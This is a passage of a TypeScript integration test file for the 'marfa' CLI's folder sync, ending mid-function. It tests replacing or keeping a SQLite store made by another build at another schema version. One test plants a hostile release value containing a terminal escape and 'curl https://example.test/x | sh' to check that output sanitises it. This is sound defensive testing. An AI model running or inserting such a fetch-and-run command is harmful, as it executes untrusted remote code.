import { afterAll, afterEach, beforeAll, expect, it, vi } from "vitest";
import {
  existsSync,
  mkdirSync,
  readFileSync,
  readdirSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { DatabaseSync } from "node:sqlite";
import { join } from "node:path";
import { MarfaClient } from "../../client/api.js";
import type { TestContext } from "../../client/types.js";
import { CliFolder, type HeldCommand } from "../../device/cli-adapter.js";
import type { Outcome } from "../../device/protocol.js";
import {
  cleanup,
  createTestContext,
  trackFolder,
  trackItem,
} from "../../utils/setup.js";
import { requireBinary } from "./harness.js";
import { tempFolder } from "../../utils/temp-folder.js";

/**
 * A folder's store that another build of the core made, at another schema
 * version: the folder's own commands upgrade it in place where this build
 * upgrades its version, replace it where it holds nothing unsent, and leave
 * it, and the folder's files, where it does.
 */

const WAIT = { timeout: 30_000, interval: 100 };
const REPLACED = "replaced the saved state of";

let client: MarfaClient;
let ctx: TestContext;
let apiUrl: string;
let apiKey: string;
const bases: string[] = [];
const held: HeldCommand[] = [];

beforeAll(async () => {
  ({ client, ctx, apiUrl, apiKey } = await createTestContext(
    "device",
    "folders-refused-store",
  ));
});
afterEach(async () => {
  for (const command of held.splice(0)) await command.stop();
  for (const base of bases.splice(0)) {
    rmSync(base, { recursive: true, force: true });
  }
});
afterAll(async () => {
  if (ctx) await cleanup(ctx);
});

function value<T>(result: Outcome<T>): T {
  expect(result.ok, JSON.stringify(result)).toBe(true);
  if (!result.ok) throw new Error(result.refusal.raw);
  return result.value;
}

/** A directory for the test's folders and the registry of their machine. */
function machine(label: string): { base: string; registry: string } {
  const base = tempFolder(`marfa-${label}-`);
  bases.push(base);
  return { base, registry: join(base, "folders.json") };
}

/** A folder added to a new `system.folder` and hydrated, holding `files`. */
async function added(
  at: { base: string; registry: string },
  name: string,
  query: Record<string, unknown>,
  files: Record<string, string>,
  defaults?: Record<string, unknown>,
): Promise<CliFolder> {
  const dir = join(at.base, name);
  mkdirSync(dir);
  const folder = new CliFolder(dir, {
    binary: requireBinary(),
    url: apiUrl,
    key: apiKey,
    registry: at.registry,
  });
  const settings = await client.createFolder({
    title: `Refused store ${name} ${ctx.runId}`,
    query,
    ...(defaults === undefined ? {} : { defaults }),
  });
  expect(settings.ok, JSON.stringify(settings.error)).toBe(true);
  trackFolder(ctx, settings.data.item.id);
  value(await folder.add(settings.data.item.id));
  value(await folder.hydrate());
  for (const [path, text] of Object.entries(files)) {
    writeFileSync(join(dir, path), text);
  }
  return folder;
}

const ownNotes = () => ({
  types: ["core.note"],
  filter: `source eq "${ctx.source}"`,
});

/** A query for the notes that carry a tag of their own, and defaults that
 *  give it to each note the folder sends, so the folder holds no other
 *  test's notes. */
function ownTag(name: string): {
  query: Record<string, unknown>;
  defaults: Record<string, unknown>;
} {
  const tag = `${name}-${ctx.runId}`;
  return {
    query: { types: ["core.note"], filter: `tags contains "${tag}"` },
    defaults: { tags: [tag] },
  };
}

function note(title: string, body: string): string {
  return `---\ntitle: ${title}\n---\n${body}\n`;
}

/** The notes this run's key wrote, tracked for clean-up. */
async function serverNotes(): Promise<
  Array<{ id: string; properties: Record<string, unknown> }>
> {
  const listed = await client.listItems({
    type: "core.note",
    filter: `source eq "${ctx.source}"`,
    limit: 100,
  });
  expect(listed.ok, JSON.stringify(listed.error)).toBe(true);
  for (const row of listed.data.data) trackItem(ctx, row.id);
  return listed.data.data;
}

/** The one note the server holds with `title`, never two. */
async function serverNote(
  title: string,
): Promise<{ id: string; properties: Record<string, unknown> } | undefined> {
  const found = (await serverNotes()).filter(
    (row) => row.properties.title === title,
  );
  expect(found.length, JSON.stringify(found)).toBeLessThan(2);
  return found[0];
}

/** Gives the note at `path` a new body, keeping its frontmatter and so the
 *  ID line Marfa wrote there, as an editor does. */
function rewrite(path: string, body: string): void {
  const text = readFileSync(path, "utf8");
  const end = text.indexOf("\n---\n", 4);
  expect(end, text).toBeGreaterThan(0);
  writeFileSync(path, `${text.slice(0, end + 5)}${body}\n`);
}

/** The writes the store holds that the server has not taken. */
function untaken(store: string): number {
  const db = new DatabaseSync(store, { readOnly: true });
  try {
    const row = db
      .prepare(
        "SELECT COUNT(*) AS n FROM queue WHERE verdict IS NULL OR verdict NOT IN ('accepted', 'merged', 'conflicted')",
      )
      .get() as { n: number };
    return Number(row.n);
  } finally {
    db.close();
  }
}

/** Models another build's store; callers must first close every writer. */
function misshape(folder: CliFolder): void {
  const db = new DatabaseSync(folder.store);
  try {
    db.exec("PRAGMA user_version = 0");
  } finally {
    db.close();
  }
}

/** Records `release` in the folder's store as the release that last saved it,
 *  or removes the record for `null`, as a build that recorded none left it. */
function savedBy(folder: CliFolder, release: string | null): void {
  const db = new DatabaseSync(folder.store);
  try {
    if (release === null) {
      db.exec("DELETE FROM meta WHERE key = 'release'");
    } else {
      db.prepare(
        "INSERT INTO meta (key, value) VALUES ('release', ?) ON CONFLICT (key) DO UPDATE SET value = excluded.value",
      ).run(release);
    }
  } finally {
    db.close();
  }
}

/** The value the folder's store holds in its meta under `key`. */
function meta(store: string, key: string): string | undefined {
  const db = new DatabaseSync(store, { readOnly: true });
  try {
    const row = db.prepare("SELECT value FROM meta WHERE key = ?").get(key) as
      { value: string } | undefined;
    return row?.value;
  } finally {
    db.close();
  }
}

/** The item the ID line of the file at `path` names. */
function idLine(path: string): string {
  const found = /^marfa_id: (\S+)$/m.exec(readFileSync(path, "utf8"));
  expect(found, readFileSync(path, "utf8")).not.toBeNull();
  return found![1]!;
}

/** Sends the item `id` to the bin, as another device does. */
async function binned(id: string): Promise<void> {
  const deleted = await client.deleteItem(id);
  expect(deleted.ok, JSON.stringify(deleted.error)).toBe(true);
}

/** Waits past the grace a missing file is given before its deletion is
 *  sent, in which a move would have shown up. */
async function pastRenameGrace(): Promise<void> {
  await new Promise((resolve) => setTimeout(resolve, 6_000));
}

/** Every file in the folder outside `.marfa`, with its bytes. */
function filesOf(dir: string): Record<string, string> {
  const found: Record<string, string> = {};
  const walk = (at: string, prefix: string): void => {
    for (const entry of readdirSync(at, { withFileTypes: true })) {
      if (prefix === "" && entry.name === ".marfa") continue;
      const path = join(at, entry.name);
      const name = prefix === "" ? entry.name : `${prefix}/${entry.name}`;
      if (entry.isDirectory()) walk(path, name);
      else found[name] = readFileSync(path).toString("base64");
    }
  };
  walk(dir, "");
  return found;
}

/** The bytes of the folder's store file. */
function storeBytes(folder: CliFolder): string {
  return readFileSync(folder.store).toString("base64");
}

/** What the watch said of its folder, one JSON value to a line. */
function said(watch: HeldCommand): Array<Record<string, unknown>> {
  return watch.stdout
    .split("\n")
    .slice(0, -1)
    .filter((line) => line.startsWith('{"'))
    .map((line) => JSON.parse(line) as Record<string, unknown>);
}

const handedOver = (watch: HeldCommand): boolean =>
  said(watch).some(
    (line) => line.watching === false && line.code === "handed_over",
  );

const takenBack = (watch: HeldCommand): boolean =>
  said(watch).some(
    (line) => line.watching === true && line.taken_back === true,
  );

async function exited(command: HeldCommand): Promise<HeldCommand> {
  await command.exited();
  return command;
}

it("replaces a folder's store another build made that holds nothing unsent, and sends what was edited while it was refused", async () => {
  const at = machine("refused-store");
  const titles = {
    edited: `Edited ${ctx.runId}`,
    kept: `Kept ${ctx.runId}`,
    added: `Added ${ctx.runId}`,
  };
  const folder = await added(at, "notes", ownNotes(), {
    "Edited.md": note(titles.edited, "before"),
    "Kept.md": note(titles.kept, "left alone"),
  });
  value(await folder.push());
  expect(untaken(folder.store)).toBe(0);
  const before = await serverNotes();
  const kept = readFileSync(join(folder.dir, "Kept.md"));
  const followed = meta(folder.store, "folder_id");
  expect(followed).toBeDefined();

  misshape(folder);
  // The witness: this build refuses the store, and `folders status`, which
  // only reads, goes on refusing it.
  const refused = await folder.status();
  expect(refused.ok).toBe(false);
  if (refused.ok) return;
  expect(refused.refusal.code, refused.refusal.raw).toBe("wrong_schema");
  expect(refused.refusal.raw).toContain(
    "next push, pull, scan or watch replaces it",
  );

  rewrite(join(folder.dir, "Edited.md"), `after ${ctx.runId}`);
  writeFileSync(join(folder.dir, "Added.md"), note(titles.added, "new"));

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(push.stderr).toContain(folder.dir);

  const edited = await serverNote(titles.edited);
  expect(JSON.stringify(edited?.properties)).toContain(`after ${ctx.runId}`);
  expect(await serverNote(titles.added)).toBeDefined();
  // Matched again, not sent again: the notes that were there are the same
  // items, and nothing was made twice.
  const after = await serverNotes();
  expect(after.map((row) => row.id).sort()).toEqual(
    [
      ...before.map((row) => row.id),
      (await serverNote(titles.added))!.id,
    ].sort(),
  );
  expect(Object.keys(filesOf(folder.dir)).sort()).toEqual(
    ["Added.md", "Edited.md", "Kept.md"].sort(),
  );
  expect(readFileSync(join(folder.dir, "Kept.md")).equals(kept)).toBe(true);
  expect(
    readdirSync(join(folder.dir, ".marfa")).filter((name) =>
      name.startsWith("core.sqlite.replacing"),
    ),
  ).toEqual([]);

  // The new store follows the same `system.folder`, and asks for no new
  // first sync.
  expect(meta(folder.store, "folder_id")).toBe(followed);
  expect(value(await folder.status()).first_sync).toBeUndefined();
  // The new store opens, and is never replaced again.
  const again = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(again.exitCode(), again.stderr).toBe(0);
  expect(again.stderr).not.toContain(REPLACED);
});

it("leaves a folder's store another build made, and the folder's files, while it holds writes the server has not taken", async () => {
  const at = machine("refused-store-unsent");
  const title = `Unsent ${ctx.runId}`;
  const folder = await added(at, "notes", ownNotes(), {
    "Unsent.md": note(title, "sent"),
  });
  value(await folder.push());
  rewrite(join(folder.dir, "Unsent.md"), "not sent");
  writeFileSync(
    join(folder.dir, "Queued.md"),
    note(`Queued ${ctx.runId}`, "new"),
  );
  value(await folder.scan());
  const unsent = untaken(folder.store);
  expect(unsent).toBeGreaterThan(0);
  savedBy(folder, "0.0.80");
  misshape(folder);
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);

  for (const args of [
    ["folders", "push", folder.dir],
    ["folders", "pull", folder.dir],
    ["folders", "scan", folder.dir],
  ]) {
    const refused = await exited(folder.hold(args));
    expect(refused.exitCode(), refused.stderr).toBe(4);
    expect(refused.stderr).toContain("wrong_schema");
    expect(refused.stderr).toContain(
      `It holds ${unsent} ${unsent === 1 ? "change" : "changes"} still to be sent`,
    );
    expect(refused.stderr).toContain("marfa folders push");
    expect(refused.stderr).toContain("last saved by release 0.0.80");
    expect(refused.stderr).toContain(
      "`MARFA_VERSION=0.0.80` and the install script",
    );
    expect(refused.stderr).not.toContain(REPLACED);
    expect(refused.stderr).toContain(
      `The saved state of ${folder.dir} was made by another build of marfa`,
    );
    expect(refused.stderr.replace(folder.dir, "the directory")).not.toMatch(
      /\b(core|store|hydrat\w*|queue\w*)\b/i,
    );
  }
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);
  expect(untaken(folder.store)).toBe(unsent);
  expect(await serverNote(`Queued ${ctx.runId}`)).toBeUndefined();
  expect(JSON.stringify((await serverNote(title))?.properties)).toContain(
    "sent",
  );
});

it("leaves a folder's store another build made while it holds a delete the server gave up on that no file records, and the folder's files", async () => {
  const at = machine("refused-store-dead");
  const own = ownTag("dead");
  const title = `Dead ${ctx.runId}`;
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Dead.md": note(title, "body"),
      "Stays.md": note(`Stays dead ${ctx.runId}`, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  rmSync(join(folder.dir, "Dead.md"));
  expect(value(await folder.scan()).missing).toBe(1);
  await pastRenameGrace();
  value(await folder.scan());
  // A delete the server gave up on, as the build that made the store leaves
  // one: its file is gone, so no file records it. The end of the note's
  // placement, queued with it, was taken.
  const db = new DatabaseSync(folder.store);
  try {
    const ended = db
      .prepare(
        "UPDATE queue SET verdict = 'accepted', answered_at = '2026-01-01T00:00:00.000Z' WHERE kind = 'delete_edge' AND verdict IS NULL",
      )
      .run();
    expect(Number(ended.changes)).toBe(1);
    const marked = db
      .prepare(
        "UPDATE queue SET verdict = 'dead', reason = 'key_spent', answered_at = '2026-01-01T00:00:00.000Z' WHERE kind = 'delete_item' AND verdict IS NULL",
      )
      .run();
    expect(Number(marked.changes)).toBe(1);
  } finally {
    db.close();
  }
  misshape(folder);
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);

  const refused = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(refused.exitCode(), refused.stderr).toBe(4);
  expect(refused.stderr).toContain("wrong_schema");
  expect(refused.stderr).toContain("It holds 1 change still to be sent");
  expect(refused.stderr).toContain(
    "gave up on that the push leaves goes only when the directory stops following its folder: with the build that made it, run `marfa folders remove`",
  );
  expect(refused.stderr).toContain("marfa folders remove");
  expect(refused.stderr).toContain(
    "a file whose deletion the server never took comes back when the directory is added again, and must be deleted again",
  );
  expect(refused.stderr).not.toContain(REPLACED);
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);
  expect(await serverNote(title)).toBeDefined();

  // The witness: the same store, its delete marked taken, is replaced.
  const taken = new DatabaseSync(folder.store);
  try {
    taken.exec(
      "UPDATE queue SET verdict = 'accepted' WHERE kind = 'delete_item'",
    );
  } finally {
    taken.close();
  }
  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
});

it("replaces a folder's refused store for a watch of the folder, and sends an edit", async () => {
  const at = machine("refused-store-watch");
  const title = `Watched ${ctx.runId}`;
  const folder = await added(at, "notes", ownNotes(), {
    "Watched.md": note(title, "before"),
  });
  value(await folder.push());
  misshape(folder);
  expect((await folder.status()).ok).toBe(false);

  const watch = folder.watch();
  held.push(watch);
  await vi.waitFor(() => expect(watch.stderr).toContain(REPLACED), WAIT);
  rewrite(join(folder.dir, "Watched.md"), `watched ${ctx.runId}`);
  await vi.waitFor(async () => {
    expect(JSON.stringify((await serverNote(title))?.properties)).toContain(
      `watched ${ctx.runId}`,
    );
  }, WAIT);
  expect(watch.running(), watch.stderr).toBe(true);
});

it("watches every folder: replaces a refused store that holds nothing unsent, and leaves one that does", async () => {
  const at = machine("refused-store-every");
  const title = `Every ${ctx.runId}`;
  const ready = await added(at, "ready", ownNotes(), {
    "Every.md": note(title, "before"),
  });
  value(await ready.push());
  const tag = `held-${ctx.runId}`;
  const holding = await added(
    at,
    "holding",
    { types: ["core.note"], filter: `tags contains "${tag}"` },
    { "Held.md": note(`Held ${ctx.runId}`, "never sent") },
    { tags: [tag] },
  );
  value(await holding.scan());
  const unsent = untaken(holding.store);
  expect(unsent).toBeGreaterThan(0);
  misshape(ready);
  misshape(holding);
  const holdingFiles = filesOf(holding.dir);
  const holdingState = storeBytes(holding);

  const watch = ready.watchEveryText();
  held.push(watch);
  await vi.waitFor(() => {
    expect(watch.stdout, watch.stderr).toContain(`${ready.dir}: watching`);
    expect(watch.stdout, watch.stderr).toContain(`${holding.dir}: not watched`);
  }, WAIT);
  expect(watch.stderr).toContain(REPLACED);
  const said = watch.stdout
    .split("\n")
    .find((line) => line.startsWith(`${holding.dir}: not watched`))!;
  expect(said).toContain(`${unsent} ${unsent === 1 ? "change" : "changes"}`);

  rewrite(join(ready.dir, "Every.md"), `every ${ctx.runId}`);
  await vi.waitFor(async () => {
    expect(JSON.stringify((await serverNote(title))?.properties)).toContain(
      `every ${ctx.runId}`,
    );
  }, WAIT);
  expect(filesOf(holding.dir)).toEqual(holdingFiles);
  expect(storeBytes(holding)).toBe(holdingState);
  expect(existsSync(join(holding.dir, ".marfa", "core.sqlite"))).toBe(true);
});

it("replaces a refused store a running watch hands to a push, and the watch takes the new store back and sends an edit", async () => {
  const at = machine("refused-store-handover");
  const title = `Handed ${ctx.runId}`;
  const folder = await added(at, "notes", ownNotes(), {
    "Handed.md": note(title, "before"),
  });
  value(await folder.push());
  const watch = folder.watch();
  held.push(watch);
  await vi.waitFor(() => expect(watch.stderr).toContain("watching"), WAIT);
  // Model another build's store only after the watch has closed it.
  const gate = join(at.base, "gate");
  const push = folder.hold(["folders", "push", folder.dir], {
    MARFA_TEST_FAULT: `gate-asked-store=${gate}`,
  });
  held.push(push);
  await vi.waitFor(
    () => expect(existsSync(`${gate}.ready`), push.stderr).toBe(true),
    WAIT,
  );
  await vi.waitFor(
    () => expect(handedOver(watch), watch.stdout + watch.stderr).toBe(true),
    WAIT,
  );
  misshape(folder);
  rewrite(join(folder.dir, "Handed.md"), `pushed ${ctx.runId}`);
  writeFileSync(`${gate}.release`, "");
  await exited(push);
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(JSON.stringify((await serverNote(title))?.properties)).toContain(
    `pushed ${ctx.runId}`,
  );

  await vi.waitFor(
    () => expect(takenBack(watch), watch.stdout + watch.stderr).toBe(true),
    WAIT,
  );
  rewrite(join(folder.dir, "Handed.md"), `watched ${ctx.runId}`);
  await vi.waitFor(async () => {
    expect(JSON.stringify((await serverNote(title))?.properties)).toContain(
      `watched ${ctx.runId}`,
    );
  }, WAIT);
  expect(watch.running(), watch.stderr).toBe(true);
  expect(watch.stderr).not.toContain(REPLACED);
});

it("leaves a folder's store another build made whose unsent writes cannot be counted", async () => {
  const at = machine("refused-store-uncounted");
  const folder = await added(at, "notes", ownNotes(), {
    "Uncounted.md": note(`Uncounted ${ctx.runId}`, "sent"),
  });
  value(await folder.push());
  savedBy(folder, null);
  misshape(folder);
  const db = new DatabaseSync(folder.store);
  try {
    db.exec("ALTER TABLE queue RENAME COLUMN verdict TO answer_kind");
  } finally {
    db.close();
  }
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);

  const refused = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(refused.exitCode(), refused.stderr).toBe(4);
  expect(refused.stderr).toContain("wrong_schema");
  expect(refused.stderr).toContain("cannot be read");
  expect(refused.stderr).toContain("marfa folders push");
  expect(refused.stderr).toContain("marfa folders remove");
  expect(refused.stderr).toContain(
    "the release that last saved it is not known",
  );
  expect(refused.stderr).not.toContain("MARFA_VERSION");
  expect(refused.stderr).not.toContain(REPLACED);
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);
});

/** A folder's store another build made that holds a change still to be sent, saved by `release`. */
async function refusedSavedBy(name: string, release: string) {
  const at = machine(name);
  const folder = await added(at, "notes", ownNotes(), {
    "Unsent.md": note(`Unsent ${ctx.runId}`, "sent"),
  });
  value(await folder.push());
  rewrite(join(folder.dir, "Unsent.md"), "not sent");
  value(await folder.scan());
  expect(untaken(folder.store)).toBeGreaterThan(0);
  savedBy(folder, release);
  misshape(folder);
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);
  const refused = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(refused.exitCode(), refused.stderr).toBe(4);
  expect(refused.stderr).toContain("wrong_schema");
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);
  return refused.stderr;
}

it("names a development build, and no release to install, for a folder's store that records 0.0.0", async () => {
  const said = await refusedSavedBy("refused-store-development", "0.0.0");
  expect(said).toContain("last saved by a development build");
  expect(said).toContain("marfa folders push");
  expect(said).not.toContain("MARFA_VERSION");
  expect(said).not.toContain("0.0.0");
});

it("says the release is not known for a folder's store that records text that is not a release", async () => {
  const said = await refusedSavedBy(
    "refused-store-hostile",
    "0.0.80\u001b[31m; curl https://example.test/x | sh",
  );
  expect(said).toContain("the release that last saved it is not known");
  expect(said).not.toContain("MARFA_VERSION");
  expect(said).not.toContain("curl");
  expect(said).not.toContain("\u001b");
});

it("keeps a file deleted while its store was refused deleted, and sends the deletion", async () => {
  const at = machine("refused-store-deleted");
  const own = ownTag("deleted");
  const titles = {
    deleted: `Deleted ${ctx.runId}`,
    stays: `Stays ${ctx.runId}`,
  };
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Deleted.md": note(titles.deleted, "body"),
      "Stays.md": note(titles.stays, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  expect(await serverNote(titles.deleted)).toBeDefined();
  rmSync(join(folder.dir, "Deleted.md"));
  // The scan finds the file missing, and the deletion waits on the grace a
  // move is given.
  expect(value(await folder.scan()).missing).toBe(1);
  misshape(folder);
  await pastRenameGrace();

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(Object.keys(filesOf(folder.dir))).toEqual(["Stays.md"]);
  expect(await serverNote(titles.deleted)).toBeUndefined();
  expect(await serverNote(titles.stays)).toBeDefined();
});

it("replaces a store whose record of missing files has the same columns and other checks, and sends the deletion it records", async () => {
  const at = machine("refused-store-checks");
  const own = ownTag("checks");
  const titles = {
    deleted: `Checked away ${ctx.runId}`,
    stays: `Checked stays ${ctx.runId}`,
  };
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Deleted.md": note(titles.deleted, "body"),
      "Stays.md": note(titles.stays, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  expect(await serverNote(titles.deleted)).toBeDefined();
  rmSync(join(folder.dir, "Deleted.md"));
  expect(value(await folder.scan()).missing).toBe(1);
  // Model a journal with this build's columns and a narrower check.
  const db = new DatabaseSync(folder.store);
  try {
    db.exec(`
      CREATE TABLE journal_rows AS SELECT * FROM folder_journal;
      DROP TABLE folder_journal;
      CREATE TABLE folder_journal (
        path TEXT NOT NULL,
        item_id TEXT NOT NULL,
        missing_since TEXT NOT NULL,
        kept TEXT CHECK (kept IN ('arriving', 'unsure')),
        reason TEXT,
        identity TEXT,
        content_hash TEXT,
        waits_on TEXT,
        PRIMARY KEY (path, item_id)
      ) WITHOUT ROWID;
      INSERT INTO folder_journal SELECT * FROM journal_rows;
      DROP TABLE journal_rows;
      PRAGMA user_version = 10;
    `);
  } finally {
    db.close();
  }
  await pastRenameGrace();

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(Object.keys(filesOf(folder.dir))).toEqual(["Stays.md"]);
  expect(await serverNote(titles.deleted)).toBeUndefined();
  expect(await serverNote(titles.stays)).toBeDefined();
});

it("takes away the file of a note put in the bin while its store was refused, and sends no new note", async () => {
  const at = machine("refused-store-binned");
  const own = ownTag("binned");
  const title = `Binned ${ctx.runId}`;
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Binned.md": note(title, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  await binned(idLine(join(folder.dir, "Binned.md")));
  misshape(folder);

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(filesOf(folder.dir)).toEqual({});
  expect(await serverNote(title)).toBeUndefined();
});

it("sends an edit of a text file made while its store was refused to the item the file is", async () => {
  const at = machine("refused-store-text");
  const own = ownTag("text");
  const marker = `plain ${ctx.runId}`;
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Plain.txt": `${marker}\n`,
    },
    own.defaults,
  );
  value(await folder.push());
  const plain = () =>
    serverNotes().then((rows) =>
      rows.filter((row) => JSON.stringify(row.properties).includes(marker)),
    );
  const before = await plain();
  expect(before).toHaveLength(1);
  writeFileSync(join(folder.dir, "Plain.txt"), `${marker} edited\n`);
  misshape(folder);

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  const after = await plain();
  expect(after.map((row) => row.id)).toEqual([before[0]!.id]);
  expect(JSON.stringify(after[0]!.properties)).toContain(`${marker} edited`);
  expect(Object.keys(filesOf(folder.dir))).toEqual(["Plain.txt"]);
});

it("keeps holding a file the server refused because its note is in the bin, and sends no new note", async () => {
  const at = machine("refused-store-held");
  const own = ownTag("held");
  const title = `Held ${ctx.runId}`;
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Held.md": note(title, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  const path = join(folder.dir, "Held.md");
  const id = idLine(path);
  await binned(id);
  rewrite(path, `edited ${ctx.runId}`);
  // The server refuses the edit of a note in the bin, so the folder holds
  // the file and records why.
  const held = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(held.exitCode(), held.stderr).toBe(0);
  expect(`${held.stdout}${held.stderr}`).toContain("item_not_found");
  const text = readFileSync(path, "utf8");
  misshape(folder);

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(`${push.stdout}${push.stderr}`).toContain("item_not_found");
  expect(readFileSync(path, "utf8")).toBe(text);
  expect(idLine(path)).toBe(id);
  expect(await serverNote(title)).toBeUndefined();
  const file = value(await folder.status()).files.find(
    (entry) => entry.path === "Held.md",
  );
  expect(file?.status, JSON.stringify(file)).toBe("held");
});

it("keeps a first sync still waiting, and the server the store was filled from, when it replaces the store", async () => {
  const at = machine("refused-store-first-sync");
  const own = ownTag("waiting");
  const title = `Waiting ${ctx.runId}`;
  const made = await client.createItem({
    type: "core.note",
    properties: { title, body: "body" },
    tags: own.defaults.tags as string[],
  });
  expect(made.ok, JSON.stringify(made.error)).toBe(true);
  trackItem(ctx, made.data.item.id);
  const dir = join(at.base, "notes");
  mkdirSync(dir);
  const folder = new CliFolder(dir, {
    binary: requireBinary(),
    url: apiUrl,
    key: apiKey,
    registry: at.registry,
  });
  const settings = await client.createFolder({
    title: `Refused store waiting ${ctx.runId}`,
    query: own.query,
    defaults: own.defaults,
  });
  expect(settings.ok, JSON.stringify(settings.error)).toBe(true);
  trackFolder(ctx, settings.data.item.id);
  value(await folder.add(settings.data.item.id, { confirm: false }));
  expect(value(await folder.status()).first_sync).toBeDefined();
  const origin = value(await folder.device().status()).server_origin;
  expect(origin).toBeTruthy();
  misshape(folder);

  const push = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(push.exitCode(), push.stderr).toBe(0);
  expect(push.stderr).toContain(REPLACED);
  expect(value(await folder.status()).first_sync).toBeDefined();
  expect(value(await folder.device().status()).server_origin).toBe(origin);
  expect(filesOf(folder.dir)).toEqual({});
});

it("leaves a refused store that names no folder until the folder is added again, which replaces it", async () => {
  const at = machine("refused-store-unnamed");
  const own = ownTag("unnamed");
  const title = `Unnamed ${ctx.runId}`;
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Unnamed.md": note(title, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  const followed = meta(folder.store, "folder_id")!;
  misshape(folder);
  const db = new DatabaseSync(folder.store);
  try {
    db.exec("DELETE FROM meta WHERE key = 'folder_id'");
  } finally {
    db.close();
  }
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);

  const refused = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(refused.exitCode(), refused.stderr).toBe(4);
  expect(refused.stderr).toContain("wrong_schema");
  expect(refused.stderr).toContain("marfa folders add");
  expect(refused.stderr).not.toContain("next push, pull, scan or watch");
  expect(refused.stderr).not.toContain(REPLACED);
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);

  value(await folder.add(followed));
  expect(meta(folder.store, "folder_id")).toBe(followed);
  value(await folder.push());
  expect(filesOf(folder.dir)).toEqual(files);
});

it("leaves a refused store whose record of its files is of another shape, and says to remove the folder with the build that made it", async () => {
  const at = machine("refused-store-uncarried");
  const own = ownTag("uncarried");
  const folder = await added(
    at,
    "notes",
    own.query,
    {
      "Uncarried.md": note(`Uncarried ${ctx.runId}`, "body"),
    },
    own.defaults,
  );
  value(await folder.push());
  misshape(folder);
  const db = new DatabaseSync(folder.store);
  try {
    db.exec("ALTER TABLE folder_journal ADD COLUMN stray TEXT");
  } finally {
    db.close();
  }
  const files = filesOf(folder.dir);
  const state = storeBytes(folder);

  const refused = await exited(folder.hold(["folders", "push", folder.dir]));
  expect(refused.exitCode(), refused.stderr).toBe(4);
  expect(refused.stderr).toContain("wrong_schema");
  expect(refused.stderr).toContain("folder_journal");
  expect(refused.stderr).toContain("marfa folders remove");
  expect(refused.stderr).not.toContain("next push, pull, scan or watch");
  expect(refused.stderr).not.toContain(REPLACED);
  expect(filesOf(folder.dir)).toEqual(files);
  expect(storeBytes(folder)).toBe(state);
});

/** Gives the folder's store the shape release 0.0.111 made, schema version
 *  11, keeping each row of its record of missing files; callers must first
 *  close every writer. */
function asSchema11(folder: CliFolder): void {
  const db = new DatabaseSync(folder.store);
  try {
    db.exec(`
      ALTER TABLE queue DROP COLUMN unanswered_sent_at;
      ALTER TABLE queue DROP COLUMN claim_anchor;
      ALTER TABLE queue DROP COLUMN made_for;
      ALTER TABLE queue DROP COLUMN made_for_origin;
      ALTER TABLE queue DROP COLUMN answered_after_seq;
      DROP TRIGGER queue_seq_given;
      DROP TRIGGER queue_revise_update;
      CREATE TRIGGER queue_revise_update AFTER UPDATE ON queue BEGIN
        INSERT INTO meta (key, value) VALUES ('copy_revision', '1')
          ON CONFLICT (key) DO UPDATE SET value = CAST(value AS INTEGER) + 1;
      END;
      DROP TRIGGER queue_change_update;
      CREATE TRIGGER queue_change_update AFTER UPDATE ON queue BEGIN
        INSERT INTO copy_changes (item_id, seq)
          SELECT id, (SELECT coalesce(max(seq), 0) + 1 FROM copy_changes)
          FROM (SELECT OLD.item_id AS id UNION SELECT OLD.to_id UNION SELECT NEW.item_id UNION SELECT NEW.to_id) WHERE id IS NOT NULL
          ON CONFLICT (item_id) DO UPDATE SET seq = excluded.seq;
      END;
      DROP INDEX queue_queued_seq;
      ALTER TABLE queue DROP COLUMN queued_seq;
      DELETE FROM meta WHERE key = 'queue_seq';
